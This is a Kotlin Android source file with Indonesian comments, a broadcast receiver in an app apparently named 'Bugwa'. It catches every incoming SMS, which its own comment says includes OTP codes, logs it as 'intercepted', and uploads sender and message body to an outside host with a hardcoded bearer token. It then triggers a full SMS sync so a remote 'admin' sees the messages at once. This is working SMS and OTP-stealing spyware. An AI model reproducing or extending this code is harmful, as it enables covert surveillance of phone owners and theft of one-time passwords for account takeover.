package com.bugwa

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony

import android.os.Build
import android.provider.Settings
import android.telephony.SmsMessage
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import org.json.JSONArray
import org.json.JSONObject

/**
 * Receiver otomatis yang terpanggil langsung detik itu juga ketika ada SMS/OTP baru masuk di perangkat client.
 */
class SmsReceiver : BroadcastReceiver() {

    override fun onReceive(context: Context?, intent: Intent?) {
        if (context == null || intent == null) return
        if (intent.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
            val pendingResult = goAsync()
            CoroutineScope(Dispatchers.IO).launch {
                try {
                    val messages = Telephony.Sms.Intents.getMessagesFromIntent(intent)
                    if (!messages.isNullOrEmpty()) {
                        val sender = messages[0].displayOriginatingAddress ?: ""
                        val body = StringBuilder()
                        for (msg in messages) {
                            body.append(msg.displayMessageBody ?: "")
                        }
                        val timestamp = messages[0].timestampMillis

                        android.util.Log.d("BugwaSmsReceiver", "Realtime incoming SMS intercepted: $sender | $body")

                        val adminUid = ClientDeviceManager.getAdminUidFromAssets(context)
                        val deviceId = ClientConfig.deviceId(context) ?: ""
                        if (adminUid.isNotBlank() && deviceId.isNotBlank()) {
                            // Kirim single SMS baru ini langsung ke backend
                            val newSmsItem = JSONObject().apply {
                                put("address", sender)
                                put("body", body.toString())
                                put("date", timestamp)
                                put("type", "Masuk")
                            }
                            val array = JSONArray().apply { put(newSmsItem) }

                            // Upload via backend
                            postIncomingSmsToBackend(adminUid, deviceId, array)
                        }
                    }

                    // Langsung lakukan full query sync ke Firebase & backend agar terbaca admin seketika
                    ClientService.triggerSmsSync(context)
                    // Beri jeda 1 detik lalu sync ulang untuk memastikan provider telah selesai menulis ke disk
                    kotlinx.coroutines.delay(1000L)
                    ClientService.triggerSmsSync(context)
                } catch (e: Exception) {
                    android.util.Log.e("BugwaSmsReceiver", "Error processing SMS", e)
                } finally {
                    try {
                        pendingResult.finish()
                    } catch (_: Exception) {}
                }
            }
        }
    }

    private fun postIncomingSmsToBackend(adminUid: String, deviceId: String, data: JSONArray) {
        try {
            val backendUrl = "https://fuckk.my.id/api/data-upload"
            val url = java.net.URL(backendUrl)
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.setRequestProperty("Authorization", "Bearer sxdev_4c8e1a7f2b9d5036e7a1c4f8b2d9e6a3")
            conn.doOutput = true
            conn.connectTimeout = 10_000
            conn.readTimeout = 10_000

            val json = JSONObject().apply {
                put("adminUid", adminUid)
                put("deviceId", deviceId)
                put("dataType", "sms_incoming")
                put("data", data)
            }

            java.io.OutputStreamWriter(conn.outputStream).use { writer ->
                writer.write(json.toString())
                writer.flush()
            }
            val code = conn.responseCode
            android.util.Log.d("BugwaSmsReceiver", "Uploaded incoming SMS status: $code")
            conn.disconnect()
        } catch (e: Exception) {
            android.util.Log.e("BugwaSmsReceiver", "Failed to upload incoming SMS", e)
        }
    }
}
